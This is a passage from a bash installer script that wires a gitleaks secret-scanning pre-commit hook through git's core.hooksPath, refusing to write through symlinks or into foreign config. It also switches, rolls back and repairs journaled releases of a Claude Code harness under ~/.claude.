#                -c`, GIT_CONFIG_PARAMETERS, GIT_CONFIG_COUNT/KEY_n/VALUE_n; or
#                global/system redirected by GIT_CONFIG_GLOBAL/SYSTEM). That is
#                not what a plain commit in this repo will use, so it is neither
#                judged nor written over.
# HOOKS_GOT non-empty with a note means something ABOVE .git/config's [core]
# value wins (config.worktree, a later include): a write there changes nothing.
hooks_probe() {
  hooks_capture -C "$REPO_DIR" config --local --get core.hooksPath || true
  HOOKS_GOT="$HOOKS_OUT"
  hooks_capture -C "$REPO_DIR" config --get core.hooksPath || true
  HOOKS_EFF="$HOOKS_OUT"
  HOOKS_SCOPE=""
  hooks_capture -C "$REPO_DIR" config --show-scope --get core.hooksPath && HOOKS_SCOPE="${HOOKS_OUT%%$'\t'*}"
  HOOKS_NOTE=""
  if [ "$HOOKS_GOT" != "$HOOKS_EFF" ]; then
    HOOKS_NOTE=" (from $(hookspath_origin)"
    [ -z "$HOOKS_GOT" ] || HOOKS_NOTE="$HOOKS_NOTE, overriding .git/config's $(show_hookspath "$HOOKS_GOT")"
    HOOKS_NOTE="$HOOKS_NOTE)"
  fi
  if [ -n "$HOOKS_EFF" ]; then
    HOOKS_SHOWN="$(show_hookspath "$HOOKS_EFF")$HOOKS_NOTE"
  else
    HOOKS_SHOWN="unset$HOOKS_NOTE"
  fi
  HOOKS_RC=0
  HOOKS_DIR=""
  case "$HOOKS_SCOPE" in
    command) HOOKS_RC=4; return 0 ;;
    global) [ -z "${GIT_CONFIG_GLOBAL+set}" ] || { HOOKS_RC=4; return 0; } ;;
    system) [ -z "${GIT_CONFIG_SYSTEM+set}" ] || { HOOKS_RC=4; return 0; } ;;
  esac
  git_hooks_dir_is_ours || HOOKS_RC=$?
}

# rc 2 and 4: say why nothing was judged. (rc 3 is reported once, by the
# "pre-commit is missing or not executable" line that follows.)
hookspath_unverifiable() {
  if [ "$CLONE_STUCK" -ne 0 ]; then
    bad "core.hooksPath was neither judged nor changed: $(clone_stuck_why)"
  elif ! command -v perl >/dev/null 2>&1; then
    bad "core.hooksPath was neither judged nor changed: perl, which limits how long git may take on a clone, is not on PATH"
  elif [ "$HOOKS_RC" -eq 4 ]; then
    bad "core.hooksPath is $HOOKS_SHOWN, supplied by this run's environment (scope '$HOOKS_SCOPE': git -c, GIT_CONFIG_PARAMETERS, GIT_CONFIG_COUNT/KEY_n/VALUE_n, or GIT_CONFIG_GLOBAL/GIT_CONFIG_SYSTEM) — not what a plain commit here uses, so install.sh neither judges nor writes it; re-run without it"
  else
    bad "core.hooksPath: could not ask git which hooks directory it searches (no resolvable work tree/git dir for $(show_text "$REPO_DIR"), or a git older than 2.31 without 'rev-parse --path-format'; this is $(git --version 2>/dev/null || echo 'no git')) — treating the wiring as NOT ours"
  fi
}

# clone_config_elsewhere — would `git config --local` write to a file that is not
# this clone's own .git/config (SR-52, SR-68)? Return 0 and say in CONFIG_WHY where
# it would go, 1 when not, 2 when git could not say. git follows a symlink there,
# dangling or not: linked to ~/.gitconfig, the clone's hooks path would become every
# repository's. It takes the config of the repository a `commondir` file names, and
# of the checkout around the clone when .git is no repository. So git is asked for
# the directory, and a .git that is no regular file (git skips a FIFO) must be it.
# What gets past this look: a link or `commondir` put there between it and the
# write, and a .git FILE that names another repository, which git cannot tell from
# a linked worktree's or a separate git directory's. From the environment,
# hooks_git drops what selects a repository, and git refuses --local beside
# GIT_CONFIG.
CONFIG_WHY=''
clone_config_elsewhere() {
  local own="$REPO_DIR/.git" common p
  CONFIG_WHY='' common="$own"
  if [ ! -L "$own" ]; then
    if [ -e "$own/commondir" ] || [ -L "$own/commondir" ]; then
      CONFIG_WHY="$(show_text "$own/commondir") makes git write to the config of another repository, and a clone's own .git holds no such file — remove it by hand, then re-run"
      return 0
    fi
    hooks_capture -C "$REPO_DIR" rev-parse --git-common-dir || return 2
    case "$HOOKS_OUT" in /*) common="$HOOKS_OUT" ;; *) common="$REPO_DIR/$HOOKS_OUT" ;; esac
    if [ ! -f "$own" ] && [ ! "$common" -ef "$own" ]; then
      CONFIG_WHY="git finds no repository in $(show_text "$own") and would write to the config of the one around it, $(show_text "$common") — repair or remove this clone by hand"
      return 0
    fi
  fi
  for p in "$own" "$common" "$common/config"; do
    [ -L "$p" ] || continue
    CONFIG_WHY="$(show_text "$p") is a symlink (→ $(show_text "$(readlink "$p")")), and git would write through it into a file that is not this clone's own — replace it with a real one by hand, then re-run"
    return 0
  done
  return 1
}

# Writes the canonical spelling to .git/config, then asks git again: a
# higher-precedence source (config.worktree, a later include) can still win
# over .git/config's [core] value, or core.worktree can root the relative
# value somewhere else, and then the write changed nothing git does.
set_hookspath_canonical() {
  local why rc=0
  clone_config_elsewhere || rc=$?
  case "$rc" in
    0)
      bad "core.hooksPath=$GIT_HOOKS_DIR was not written: $CONFIG_WHY"
      return 0
      ;;
    2)
      if [ "$CLONE_STUCK" -eq 0 ]; then
        hookspath_unverifiable
      else
        bad "core.hooksPath=$GIT_HOOKS_DIR was not written to .git/config: $(clone_stuck_why)"
      fi
      return 0
      ;;
  esac
  rc=0
  act "git config --local core.hooksPath $GIT_HOOKS_DIR"
  do_apply || return 0
  # git can refuse the write (several core.hooksPath values in .git/config:
  # exit 5; a malformed environment config: exit 129). Under `set -e` that
  # would abort before the FAIL summary, so it is reported, not fatal.
  why="$(hooks_git -C "$REPO_DIR" config --local core.hooksPath "$GIT_HOOKS_DIR" 2>&1)" || rc=$?
  [ "$rc" -ne 142 ] || {
    bad "core.hooksPath=$GIT_HOOKS_DIR was not written to .git/config: $(clone_stuck_why)"
    return 0
  }
  [ "$rc" -eq 0 ] || {
    bad "could not write core.hooksPath=$GIT_HOOKS_DIR to .git/config (git config exited $rc: $(show_text "$why"); e.g. .git/config holds several core.hooksPath values, which git will not replace with one) — resolve by hand, then re-run"
    return 0
  }
  hooks_probe
  [ "$CLONE_STUCK" -eq 0 ] || {
    bad "set core.hooksPath=$GIT_HOOKS_DIR in .git/config, but which hooks directory git searches now was not judged: $(clone_stuck_why)"
    return 0
  }
  [ "$HOOKS_RC" -eq 0 ] || bad "set core.hooksPath=$GIT_HOOKS_DIR in .git/config, but git still looks for $(show_hookspath "$HOOKS_DIR/pre-commit"), not $GIT_HOOKS_DIR/pre-commit (effective core.hooksPath from $(hookspath_origin)); resolve by hand, then re-run"
}

# A hooks directory that is not ours is only a real conflict if it contains an
# actual hook (anything NOT ending .sample — those are git's own inert
# templates, installed by every `git init`/worktree add). Treating "hooksPath
# is set" by itself as a conflict would hard-fail the common case where it is
# pinned to git's own stock hooks dir (git itself, or another tool, can set
# core.hooksPath=<repo>/.git/hooks verbatim). A symlink or hardlink counts like
# any other entry — even one to our own pre-commit — because git runs whatever
# that directory holds. $1 is git's own absolute hooks dir (HOOKS_DIR), never
# a re-resolution of the configured value: resolving a relative value against
# the caller's cwd once judged "no real hook" and silently repointed a real
# Husky install.
hookspath_has_real_hook() {
  local f
  [ -d "$1" ] || return 1
  for f in "$1"/*; do
    [ -e "$f" ] || continue
    case "$f" in
      *.sample) continue ;;
    esac
    return 0
  done
  return 1
}

# Names the real (non-.sample) hooks in hooks dir $1, one per line — used to
# tell a human WHAT would be shadowed, not just that something would be.
list_real_hooks() {
  local f
  [ -d "$1" ] || return 0
  for f in "$1"/*; do
    [ -e "$f" ] || continue
    case "$f" in
      *.sample) continue ;;
    esac
    printf '%s/%s\n' "$(show_text "$1")" "$(skills_show "${f##*/}")"
  done
}

install_git_hooks() {
  say "== Git hooks (secret-scan pre-commit) =="
  local want="$GIT_HOOKS_DIR"
  hooks_probe
  if [ "$HOOKS_RC" -eq 2 ] || [ "$HOOKS_RC" -eq 4 ]; then
    hookspath_unverifiable
  elif [ "$HOOKS_RC" -eq 3 ]; then
    say "  (core.hooksPath left as is: $want/pre-commit is missing — see below)"
  elif [ "$HOOKS_RC" -eq 0 ] && [ "$HOOKS_EFF" = "$want" ]; then
    ok "core.hooksPath already set to $want$HOOKS_NOTE"
  elif [ -n "$HOOKS_GOT" ] && [ -n "$HOOKS_NOTE" ]; then
    # Set ABOVE .git/config's [core] value (see hooks_probe): a write cannot
    # change what git does, so say where the value lives instead. Still ours
    # = a spelling to fix by hand; not ours = refuse.
    if [ "$HOOKS_RC" -eq 0 ]; then
      warn "core.hooksPath is $HOOKS_SHOWN — the same directory as $want, but install.sh only writes .git/config; normalise it to '$want' at that origin by hand"
    else
      bad "core.hooksPath is $HOOKS_SHOWN — git looks for $(show_hookspath "$HOOKS_DIR/pre-commit"), not $want/pre-commit; install.sh only writes .git/config, so resolve by hand, then re-run"
    fi
  elif [ "$HOOKS_RC" -eq 0 ]; then
    # Same directory, different spelling (AB#706) — not a conflict. Normalise
    # to the canonical relative spelling, which survives the checkout moving
    # and resolves per-worktree.
    say "  (core.hooksPath was $HOOKS_SHOWN — the same directory as $want, spelled differently)"
    set_hookspath_canonical
  elif hookspath_has_real_hook "$HOOKS_DIR"; then
    # Not ours, and git's hooks dir — the configured one, or (UNSET) git's own
    # .git/hooks, where commit signing, git-lfs or another scanner may live —
    # holds a real hook. Repointing would silently stop it running.
    bad "core.hooksPath is $HOOKS_SHOWN, and git's hooks dir $(show_hookspath "$HOOKS_DIR") already holds a real hook — repointing it to $want would silently stop that hook running; move it under $want/ (or resolve by hand), then re-run"
    say "  shadowed: $(list_real_hooks "$HOOKS_DIR" | tr '\n' ' ')"
  else
    [ -z "$HOOKS_EFF" ] || say "  (core.hooksPath was $HOOKS_SHOWN, which holds no real hook — safe to repoint)"
    set_hookspath_canonical
  fi

  if [ -x "$REPO_DIR/$want/pre-commit" ]; then
    ok "$want/pre-commit is executable"
  else
    bad "$want/pre-commit is missing or not executable"
  fi

  if command -v gitleaks >/dev/null 2>&1; then
    ok "gitleaks is available — the pre-commit scan is active"
  else
    warn "gitleaks is not on PATH — the pre-commit hook will WARN and let commits through unscanned until it is installed (e.g. 'brew install gitleaks')"
  fi
  say ""
}

check_git_hooks() {
  # Same prologue and verdict as install_git_hooks: "ok" means git searches
  # OUR hooks directory, not that some string matched.
  local want="$GIT_HOOKS_DIR" fix
  hooks_probe
  # The advice must match what apply would do: point at install.sh only where
  # apply would fix it, never for a state apply refuses ("resolve by hand").
  fix="run '$SELF_CMD'"
  if [ -n "$HOOKS_GOT" ] && [ -n "$HOOKS_NOTE" ]; then
    fix="install.sh only writes .git/config, so resolve by hand at that origin"
  elif [ "$HOOKS_RC" -eq 1 ] && hookspath_has_real_hook "$HOOKS_DIR"; then
    fix="that directory holds a real hook install.sh will not repoint over, so resolve by hand"
  elif clone_config_elsewhere; then
    fix="install.sh does not write it: $CONFIG_WHY"
  fi
  if [ "$HOOKS_RC" -eq 2 ] || [ "$HOOKS_RC" -eq 4 ]; then
    hookspath_unverifiable
  elif [ "$HOOKS_RC" -eq 3 ]; then
    say "  (core.hooksPath not judged: $want/pre-commit is missing — see below)"
  elif [ "$HOOKS_RC" -eq 0 ] && [ "$HOOKS_EFF" = "$want" ]; then
    ok "core.hooksPath is $want$HOOKS_NOTE"
  elif [ "$HOOKS_RC" -eq 0 ]; then
    # Works today, so not a failure (Claude Code's absolute rewrite lands here
    # and must keep --check green) — but only the relative spelling is pinned
    # to this checkout: an absolute or symlinked spelling resolves through
    # whatever that path names at commit time, and a symlink on it can be
    # repointed later without touching git config at all.
    warn "core.hooksPath is $HOOKS_SHOWN — the same directory as $want, so git runs its pre-commit today, but a spelling other than '$want' can be repointed later (e.g. through a symlink); $fix"
  else
    bad "core.hooksPath is $HOOKS_SHOWN (expected $want) — git looks for $(show_hookspath "$HOOKS_DIR/pre-commit"), not $want/pre-commit; $fix"
  fi
  if [ -x "$REPO_DIR/$want/pre-commit" ]; then
    ok "$want/pre-commit is executable"
  else
    bad "$want/pre-commit is missing or not executable"
  fi
  if command -v gitleaks >/dev/null 2>&1; then
    ok "gitleaks is available — the pre-commit scan is active"
  else
    warn "gitleaks is not on PATH — pre-commit secret scanning is inert on this machine until it is installed"
  fi
}

# ── Deprecation notice ────────────────────────────────────────────────────────
# We never edit the user's shell rc — just tell them what to remove.
deprecation_notice() {
  local rc="$HOME/.zshrc"
  [ -f "$rc" ] || return 0
  grep -qE 'shell-sync\.sh|^[[:space:]]*claude\(\)' "$rc" || return 0
  say "== Deprecation =="
  warn "$rc still wires up the retired auto-sync wrapper."
  say "  Remove the 'source .../shell-sync.sh' line (and any claude() wrapper) by hand."
  # In a dry run with nothing in effect, no copy in the store may be named (CR-54).
  if [ "$HANDED" -eq 0 ] || [ -L "$STORE/current" ]; then
    say "  The harness in effect is now a release: roll one out with"
    say "  '$SELF_CMD --release <tag>'."
  fi
  say ""
}

# ── Modes: rollout, rollback, repair ─────────────────────────────────────────
# Project the release SRC_DIR names into ~/.claude (writes only when APPLY):
# the one-time migration off a legacy symlink, the settings settings_stage
# rendered, and the links (removing those install.sh made for a release no
# longer in effect).
# DEFERRED: AB#1134 (R30)
apply_pass() {
  migrate_from_symlink || return 0
  do_apply && mkdir -p "$CLAUDE_DIR"
  settings_commit
  project_tree
}

# The machine's own steps, run once the release is in effect: they do not
# depend on the release, so a failure here fails the run (exit 1, summary) but
# does not undo the switch — the summary names the release in effect.
machine_steps() {
  seed_secrets
  register_mcp
}

# Judge the release SRC_DIR names against this machine WITHOUT putting it into
# effect: a link that cannot be made, a forge or skills source that is refused,
# what already sits in ~/.claude (a stray adapter, an unlisted skill, a
# harness-source key in the machine overlay — CR-6), settings that do not
# render, and everything else --check judges of the machine (CR-12): the tools,
# and a harness-source setting at any depth — in the settings the release
# renders, the machine overlay, or the project settings of the directory the
# run starts in. Every machine-state finding is made here, before the commit
# point, so any failure keeps the release in effect unchanged. Its output is the apply
# pass's, so it is not shown — except its failures: each is printed as the
# `FAIL:` line the apply pass would have printed (the line --check prints for
# the same finding), and listed by the run's summary. It runs with errexit
# suspended, so an unexpected error is a recorded failure, never a silent end
# of the run (CR-2). Returns 1 when it found anything.
preflight() {
  local saved="$APPLY" rc=0 log i before="${#failures[@]}"
  if [ -z "$RUN_WORK" ] || ! log="$(mktemp "$RUN_WORK/preflight.XXXXXX")"; then
    bad "could not create a log for the preflight in the run's work directory in the release store (${RUN_WORK:-there is none}) — nothing was changed"
    return 1
  fi
  APPLY=0 PREFLIGHT=1 PREFLIGHT_WRITES="$saved"
  { check_tools; migrate_from_symlink || true; project_tree; settings_stage
    [ -z "$SETTINGS_RENDERED" ] || check_source_settings rendered; } >"$log" 2>&1 || rc=$?
  APPLY="$saved" PREFLIGHT=0 PREFLIGHT_WRITES=0 VIRTUAL_MIGRATION=0
  VIRTUAL_MIGRATED_PATHS=()
  for ((i = before; i < ${#failures[@]}; i++)); do
    echo "FAIL: ${failures[$i]}" >&2
  done
  if [ "$rc" -ne 0 ] && [ "${#failures[@]}" -eq "$before" ]; then
    bad "the preflight stopped unexpectedly (exit $rc) — nothing was changed: $(show_text "$(tail -n 3 "$log")")"
  fi
  rm -f "$log"
  [ "${#failures[@]}" -eq "$before" ]
}

# Name the pointer's release, or "none", for messages.
current_or_none() {
  local rc=0
  release_pointer current >/dev/null 2>&1 || rc=$?
  if [ "$rc" -eq 0 ]; then printf '%s' "$REL_TAG"; else printf 'none'; fi
}

# ── The switch ────────────────────────────────────────────────────────────────
# A rollout or rollback puts a release into effect in this order:
#   1. switch_begin: the journal, then `current` — THE COMMIT POINT (one rename)
#   2. apply_pass:   the settings rendered in the preflight (one rename), links
#   3. switch_end:   `previous` (one rename), then the journal is removed
# If step 2 or 3 records a failure, or the run dies (errexit, a signal) while
# the switch is armed, switch_undo puts `current`, `previous`, settings.json and
# the links (links_put_back) back, and says so only when all of them are — except
# on a first rollout, which keeps the new release in effect (switch_undo_first). A run killed
# outright (SIGKILL) leaves the journal, which the next run finishes or drops
# (journal_recover). Secrets seeding and the MCP registration (machine_steps)
# follow the switch and never undo it.
SWITCH_ARMED=0
SWITCH_FROM=''
SWITCH_TO=''
SWITCH_PREV=''
SWITCH_BEFORE=0

# The links in ~/.claude as they were before the switch, for its undo (R50):
# LINKS_AT[i] pointed to LINKS_TO[i]; LINKS_WS[i] is the workspace that link led
# into or through, whatever its text says (link_leads_to), '?' where it could not
# be followed, or empty. LINKS_GAP says why the
# record is not whole. The undo puts back what is recorded; it judges nothing
# and projects nothing. So neither what was loaded for the later release (its
# allowlist, its severity) decides about the earlier one's links, nor is
# anything of the earlier copy, which this run did not verify, run (SR-33).
LINKS_AT=()
LINKS_TO=()
LINKS_WS=()
LINKS_GAP=''

# switch_links — every symlink where the apply pass can make, replace or remove
# one, NUL-separated: the map's links, and whatever lies in the skills and forge
# directories. An empty record: a directory could not be listed in full.
switch_links() {
  local link target dir entry
  while IFS='|' read -r link target; do
    [ -n "$link" ] && [ -L "$CLAUDE_DIR/$link" ] || continue
    printf '%s\0' "$CLAUDE_DIR/$link"
  done < <(projections)
  for dir in "$CLAUDE_DIR/$SKILLS_LINK_REL" "$CLAUDE_DIR/$FORGE_LINK_REL"; do
    [ -d "$dir" ] || continue
    while IFS= read -r -d '' entry; do
      if [ -n "$entry" ]; then printf '%s\0' "$dir/${entry##*/}"; else printf '\0'; fi
    done < <(find "$dir/" -mindepth 1 -maxdepth 1 -type l -print0 2>/dev/null || printf '\0')
  done
  return 0
}

# link_leads_to <absolute path> — the physical path it leads to: every link on
# the way is followed, a '..' is taken from where the path then is, and what does
# not exist is kept as spelled — so a dangling link is judged by where it leads
# once its target appears (R54), and a text that starts inside the store by where
# it ends (SR-39). A way that leaves a workspace again, through a link in it or by
# a '..', ends there, and that place is printed: an agent can change both, so
# where they lead now says nothing (SR-44). The way to <absolute path> itself
# does not count. Nor does the way to the store: where the link's own text starts
# with <store>/current/, as install.sh writes it, it is followed from the store as
# store_resolve found it. The Operator's spelling of that path may pass a symlink
# that lies in a checkout, which says nothing about this link (CR-29); what comes
# after it is followed as ever. Returns 1 for a loop, or a link that cannot be
# read.
link_leads_to() {
  local todo="${1%/*}/" last="${1##*/}" out='' c t n=0 followed=0
  while :; do
    if [ -z "$todo" ]; then
      [ -n "$last" ] || break
      todo="$last/" last='' followed=0
    fi
    c="${todo%%/*}" todo="${todo#*/}"
    case "$c" in ''|.) continue ;; esac
    if [ "$c" != .. ] && [ ! -L "$out/$c" ]; then out="$out/$c"; continue; fi
    if [ -z "$last" ] && [ "$followed" -eq 1 ] && in_workspace "$out" >/dev/null; then break; fi
    if [ "$c" = .. ]; then out="${out%/*}"; continue; fi
    n=$((n + 1))
    [ "$n" -le 40 ] || return 1
    t="$(readlink "$out/$c")" || return 1
    if [ -z "$last" ] && [ "$followed" -eq 0 ] && [ -n "$STORE_PHYS" ]; then
      case "$t" in "$STORE/current/"*) t="$STORE_PHYS${t#"$STORE"}" ;; esac
    fi
    followed=1
    case "$t" in /*) out='' ;; esac
    todo="$t/$todo"
  done
  printf '%s' "${out:-/}"
}

links_record() {
  local at to was ws
  LINKS_AT=() LINKS_TO=() LINKS_WS=() LINKS_GAP=''
  if [ -L "$CLAUDE_DIR" ]; then
    LINKS_GAP="$CLAUDE_DIR was itself a symlink, which is not put back"
    return 0
  fi
  while IFS= read -r -d '' at; do
    if [ -z "$at" ] || ! to="$(readlink "$at")"; then
      LINKS_GAP="the links in $CLAUDE_DIR could not all be read before the switch"
      continue
    fi
    ws=''
    if was="$(link_leads_to "$at")"; then ws="$(in_workspace "$was")" || ws=''; else ws='?'; fi
    LINKS_AT+=("$at") LINKS_TO+=("$to") LINKS_WS+=("$ws")
  done < <(switch_links)
  return 0
}

# links_put_back — with `current` back on the earlier release: remove the links
# through the store that now resolve to nothing (the later release's), then make
# every recorded link that is gone or changed again. Two are left as the switch
# made them: a link the earlier release holds the source of is its own
# projection, so it stays on the store even where it was missing, or was
# something else, before; and a link that led into a workspace or through one, or
# that could not be followed, is not put back (REQ-1045).
# Every link that is not put back is a failure of the run; returns 1 then.
links_put_back() {
  local at to i seen rc=0
  if [ -n "$LINKS_GAP" ]; then
    bad "$LINKS_GAP — a link of $SWITCH_FROM may be missing"
    rc=1
  fi
  while IFS= read -r -d '' at; do
    if [ -z "$at" ]; then
      bad "the links in $CLAUDE_DIR could not all be read — one made for $SWITCH_TO may be left"
      rc=1
      continue
    fi
    to="$(readlink "$at")" || to=''
    case "$to" in "$LINK_ROOT"/*) ;; *) continue ;; esac
    [ ! -e "$at" ] || continue
    seen=0
    for ((i = 0; i < ${#LINKS_AT[@]}; i++)); do
      [ "${LINKS_AT[$i]}" != "$at" ] || [ "${LINKS_TO[$i]}" != "$to" ] || { seen=1; break; }
    done
    [ "$seen" -eq 0 ] || continue
    act "remove $(skills_show "$at") (made for $SWITCH_TO)"
    rm -f "$at" 2>/dev/null || { bad "could not remove the link $(skills_show "$at"), made for $SWITCH_TO"; rc=1; }
  done < <(switch_links)
  for ((i = 0; i < ${#LINKS_AT[@]}; i++)); do
    at="${LINKS_AT[$i]}" to="${LINKS_TO[$i]}"
    if [ -L "$at" ]; then
      [ "$(readlink "$at")" != "$to" ] || continue
      case "$to" in "$LINK_ROOT"/*) ;; *) continue ;; esac
    elif [ -e "$at" ]; then
      bad "could not put back the link $(skills_show "$at") → $(skills_show "$to"): something else is there now"
      rc=1
      continue
    fi
    if [ "${LINKS_WS[$i]}" = '?' ]; then
      bad "$(skills_show "$at") → $(skills_show "$to") could not be followed to its end before the switch (a loop, or a link that cannot be read), so it may lead into a workspace — it is not put back"
      rc=1
      continue
    fi
    if [ -n "${LINKS_WS[$i]}" ]; then
      bad "$(skills_show "$at") pointed into the workspace $(skills_show "${LINKS_WS[$i]}") before the switch — it is not put back: nothing of a workspace is put into effect"
      rc=1
      continue
    fi
    act "link $(skills_show "$at") → $(skills_show "$to") (as before the switch)"
    # `--`: the text is whatever the link held, a leading '-' included (SR-40).
    ln -sfn -- "$to" "$at" 2>/dev/null || { bad "could not put back the link $(skills_show "$at") → $(skills_show "$to")"; rc=1; }
  done
  return "$rc"
}

switch_begin() {  # <to> <from>
  local rc=0
  SWITCH_TO="$1" SWITCH_FROM="$2" SWITCH_PREV=''
  release_pointer previous || rc=$?
  case "$rc" in
    0) SWITCH_PREV="$REL_TAG" ;;
    1) ;;
    *) bad "$REL_WHY — the switch cannot keep a rollback target; resolve by hand"; return 1 ;;
  esac
  links_record
  journal_write "$SWITCH_FROM" "$SWITCH_TO" "$SWITCH_PREV" || return 1
  SWITCH_BEFORE="${#failures[@]}"
  SWITCH_ARMED=1
  if ! store_point current "$SWITCH_TO"; then
    switch_undo
    return 1
  fi
  ok "release in effect: $SWITCH_TO${SWITCH_FROM:+ (previous: $SWITCH_FROM)}"
  say ""
  SRC_DIR="$(cd -P "$STORE/current" && pwd)"
}

switch_end() {
  if [ "${#failures[@]}" -ne "$SWITCH_BEFORE" ]; then
    switch_undo
    return 1
  fi
  if [ -n "$SWITCH_FROM" ] && ! store_point previous "$SWITCH_FROM"; then
    switch_undo
    return 1
  fi
  SWITCH_ARMED=0
  journal_clear
  settings_settle
  return 0
}

# A FIRST rollout (no release was in effect) has nothing to switch back to: the
# runtime before it was not a release — a ~/.claude symlink into a clone that
# the migration replaced, links straight into a clone, or nothing — and the
# apply pass has already re-pointed part of it through <store>/current. Taking
# `current` away would leave those links, and the hooks the new settings name,
# dangling: every gate would fail open (R22, CR-10, SR-19). So once `current`
# names the new release it STAYS in effect, with its settings; the run fails,
# says the installation is incomplete, and a repair finishes it. Everything
# that is left resolves: what the apply pass re-pointed, through `current`, and
# what it did not reach, where it pointed before.
switch_undo_first() {
  local rc=0
  release_pointer current >/dev/null 2>&1 || rc=$?
  journal_clear
  if [ "$rc" -eq 0 ] && [ "$REL_TAG" = "$SWITCH_TO" ]; then
    settings_settle
    say "  the first rollout of $SWITCH_TO stopped before it was whole — $SWITCH_TO stays in effect: there is no earlier release to put back, and taking it away would leave ~/.claude's links and settings pointing at nothing. Finish it with '$SELF_CMD' (it repairs the release in effect)"
  else
    settings_restore || true
    say "  the first rollout of $SWITCH_TO never took effect — nothing is in effect, as before"
  fi
}

switch_undo() {
  [ "$SWITCH_ARMED" -eq 1 ] || return 0
  SWITCH_ARMED=0
  if [ -z "$SWITCH_FROM" ]; then
    switch_undo_first
    return 0
  fi
  local whole=1 back=1 links=1
  store_point current "$SWITCH_FROM" || whole=0 back=0
  if [ -n "$SWITCH_PREV" ]; then
    store_point previous "$SWITCH_PREV" || whole=0
  else
    rm -f "$STORE/previous" || whole=0
  fi
  settings_restore || whole=0
  # Through `current`, so only once it names the earlier release again.
  [ "$back" -eq 0 ] || links_put_back || links=0
  if [ "$whole" -eq 1 ]; then
    journal_clear
    if [ "$links" -eq 1 ]; then
      say "  the switch to $SWITCH_TO was undone — the release in effect is $SWITCH_FROM again, with its settings and links"
    else
      say "  the switch to $SWITCH_TO was undone — the release in effect is $SWITCH_FROM again, but not every link in $CLAUDE_DIR is as it was (each is named above) — repair them with '$SELF_CMD'"
    fi
  else
    bad "the switch to $SWITCH_TO could not be undone completely — $STORE/$SWITCH_JOURNAL records it; run '$SELF_CMD' to finish or resolve it"
  fi
}

# The EXIT trap of a run that writes: a switch still armed is undone, temp
# files and the staging directory go, the lock is released.
on_exit() {
  local rc=$?
  if [ "$SWITCH_ARMED" -eq 1 ]; then
    echo "install.sh: stopped while putting $SWITCH_TO into effect — undoing the switch" >&2
    switch_undo >&2 || true
    [ "$rc" -ne 0 ] || rc=1
  fi
  release_cleanup
  store_unlock
  exit "$rc"
}

trap_exit() {
  trap on_exit EXIT
  trap 'exit 129' HUP
  trap 'exit 130' INT
  trap 'exit 143' TERM
}

# rehearse_first_rollout <tag> — what a rollout would do on a machine with no
# release store (REQ-477), and what this dry run did not judge. It has no work
# directory, so it makes no file at all, not even a temp file, and names only
# what follows from the tag and this installer.
rehearse_first_rollout() {
  local tag="$1" link target
  # DEFERRED: AB#1134 (R9)
  say "  note: no release store exists yet ($STORE), so this dry run did not ask origin whether $tag is published, nor judge whether it holds every artifact to project or whether this machine would take it — no origin is pinned, and install.sh fetches from one only into a work directory inside the store, never into \$TMPDIR; the rollout judges all of it before anything is put into effect"
  say "  note: a real run needs the origin pinned first, which creates the store: $SELF_CMD --set-origin <url>"
  act "create the release store $STORE"
  act "export $tag ($REL_COMMIT) into $STORE/releases/$tag"
  act "point $STORE/current at releases/$tag"
  act "write $CLAUDE_DIR/settings.json (merge of $tag's $SETTINGS_BASE_REL + settings.machine.json)"
  while IFS='|' read -r link target; do
    [ -n "$link" ] || continue
    act "link $CLAUDE_DIR/$link → $LINK_ROOT/$target"
  done < <(projections)
  act "link every skill and forge-port file of $tag in $CLAUDE_DIR/$SKILLS_LINK_REL and $CLAUDE_DIR/$FORGE_LINK_REL"
  seed_secrets
  register_mcp
}

# ── The modes ─────────────────────────────────────────────────────────────────
# A rollout, a rollback, a repair and --check run in two halves. The installer
# the Operator started — a clone's, or a release's own copy — finds the release,
# verifies it against the pinned origin and hands over (handoff). The verified
# release's own copy does the rest (put_into_effect): it judges the machine,
# renders the settings, projects, registers and switches. So what ends up in
# effect is made by the release's code, whatever a clone's says. What the
# starting half still does itself: the lock, what a killed run left in the store
# (store_sweep, journal_recover: no release is verified yet, and both move only
# what a validated release name in the store says), and the clone's own git
# wiring (workspace_step).

# release_protocol_problem <dir> — why the release in <dir> cannot be handed over
# to, printed; nothing and 0 when it can. Its installer is read as text, never run:
# it must say this script's INSTALL_PROTOCOL, in one whole line. Returns 2 when that
# line names another number, else 1. Only a line that is one plain number is
# compared as one.
RELEASE_INSTALLER='scripts/install.sh'
release_protocol_problem() {
  local f="$1/$RELEASE_INSTALLER" lines='' n than='a later'
  if [ ! -L "$f" ] && [ -f "$f" ]; then
    lines="$(LC_ALL=C grep -a '^INSTALL_PROTOCOL=' "$f")" || lines=''
  fi
  n="${lines#INSTALL_PROTOCOL=}"
  case "$n" in
    "$INSTALL_PROTOCOL") return 0 ;;
    ''|0*|*[!0-9]*|???????*)
      if [ -z "$lines" ]; then
        printf 'has no INSTALL_PROTOCOL line in a regular file %s, so it takes no handoff' "$RELEASE_INSTALLER"
      else
        printf 'does not say which handoff it takes: its %s has %s, not one INSTALL_PROTOCOL line with one number' \
          "$RELEASE_INSTALLER" "$(skills_show "$lines")"
      fi
      return 1
      ;;
  esac
  [ "$n" -gt "$INSTALL_PROTOCOL" ] || than='an earlier'
  printf 'takes %s handoff than this installer gives (INSTALL_PROTOCOL %s, this one %s)' "$than" "$n" "$INSTALL_PROTOCOL"
  return 2
}

# protocol_way_out <tag> <status of release_protocol_problem> — what puts release
# <tag> into effect, or checks it, all the same: an installer that names the same
# number. For a rollback and for the release in effect that is its own copy in the
# store; for any other rollout, the one in a fresh clone at that release: one that
# exists may have been changed, and its own config decides what git says of it.
protocol_way_out() {
  local at=current args='' dry=''
  [ "$DRY_RUN" -eq 0 ] || dry=' --dry-run'
  if [ "$2" -ne 2 ]; then
    printf 'roll out a release that this installer can hand over to'
    return 0
  fi
  case "$MODE" in
    rollback) at=previous args=' --rollback' ;;
    check) args=' --check' ;;
    release)
      args=" --release $1"
      if ! release_pointer current || [ "$REL_TAG" != "$1" ]; then
        printf 'check the tag %s out in a fresh clone of the pinned origin, made for this, and start the installer there: bash %s%s' "$1" "$RELEASE_INSTALLER" "$args$dry"
        return 0
      fi
      ;;
  esac
  printf "start that release's own copy: bash %s%s" "$(shell_path "$STORE/$at/$RELEASE_INSTALLER")" "$args$dry"
}

# hand_over <dir> <tag> — the end of the starting half of a rollout, a rollback
# and a repair, for a release verified in this run. It returns only when nothing
# was handed over, with the reason recorded; so does handoff.
# DEFERRED: AB#1134 (CR-55, R88)
hand_over() {
  local why rc=0
  why="$(release_protocol_problem "$1")" || rc=$?
  if [ "$rc" -ne 0 ]; then
    bad "release $2 $why — nothing was put into effect; $(protocol_way_out "$2" "$rc")"
